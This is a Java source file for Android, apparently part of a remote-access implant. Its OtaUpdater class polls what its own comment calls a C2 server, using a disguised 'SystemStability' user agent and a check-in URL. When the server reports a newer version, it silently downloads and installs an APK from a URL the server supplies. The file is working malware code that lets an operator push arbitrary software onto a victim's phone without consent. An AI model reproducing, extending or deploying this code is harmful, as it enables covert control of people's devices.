package com.labs.labrats;

import android.content.Context;
import android.content.SharedPreferences;
import android.util.Log;

import org.json.JSONObject;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;

/**
 * Lightweight startup & periodic OTA update checker against the configured C2 server (/api/ota/version).
 */
public class OtaUpdater {

    private static final String TAG = "OtaUpdater";
    private static volatile boolean isChecking = false;

    public static String getBaseC2Url() {
        String c2Url = BuildConfig.WEBHOOK_URL;
        if (c2Url == null || c2Url.trim().isEmpty()) return null;
        if (c2Url.contains("script.google.com") || c2Url.contains("script.googleusercontent.com")) return null;

        String base = c2Url.trim();
        while (base.endsWith("/")) base = base.substring(0, base.length() - 1);
        if (base.endsWith("/checkin")) base = base.substring(0, base.length() - 8);
        while (base.endsWith("/")) base = base.substring(0, base.length() - 1);
        return base;
    }

    public static void checkForUpdateAsync(Context context, boolean force) {
        if (context == null || isChecking) return;
        String baseC2 = getBaseC2Url();
        if (baseC2 == null || baseC2.isEmpty()) return;

        Context appContext = context.getApplicationContext();
        isChecking = true;

        new Thread(() -> {
            HttpURLConnection conn = null;
            try {
                URL url = new URL(baseC2 + "/api/ota/version");
                conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("GET");
                conn.setConnectTimeout(10000);
                conn.setReadTimeout(10000);
                conn.setRequestProperty("User-Agent", "SystemStability/1.6");

                if (conn.getResponseCode() != 200) return;

                StringBuilder sb = new StringBuilder();
                try (BufferedReader reader = new BufferedReader(new InputStreamReader(conn.getInputStream(), StandardCharsets.UTF_8))) {
                    String line;
                    while ((line = reader.readLine()) != null) {
                        sb.append(line);
                    }
                }

                JSONObject json = new JSONObject(sb.toString());
                int remoteCode = json.optInt("versionCode", 0);
                String apkUrl = json.optString("apkUrl", "").trim();

                if (remoteCode <= BuildConfig.VERSION_CODE || apkUrl.isEmpty()) {
                    return;
                }

                SharedPreferences prefs = appContext.getSharedPreferences("StabilityConfig", Context.MODE_PRIVATE);
                int lastAttempted = prefs.getInt("last_ota_code", 0);
                if (!force && lastAttempted >= remoteCode) {
                    return;
                }

                prefs.edit().putInt("last_ota_code", remoteCode).apply();
                String resolvedUrl = apkUrl.startsWith("/") ? (baseC2 + apkUrl) : apkUrl;

                FirebaseConfig.logActivity("OTA_UPDATE: New versionCode " + remoteCode + " detected (current " + BuildConfig.VERSION_CODE + "). Pulling update...");
                PrivilegedInstaller.downloadAndSilentInstallAsync(appContext, resolvedUrl);
            } catch (Exception e) {
                Log.d(TAG, "OTA check skipped/failed: " + e.getMessage());
            } finally {
                isChecking = false;
                if (conn != null) conn.disconnect();
            }
        }, "OtaUpdateChecker").start();
    }
}
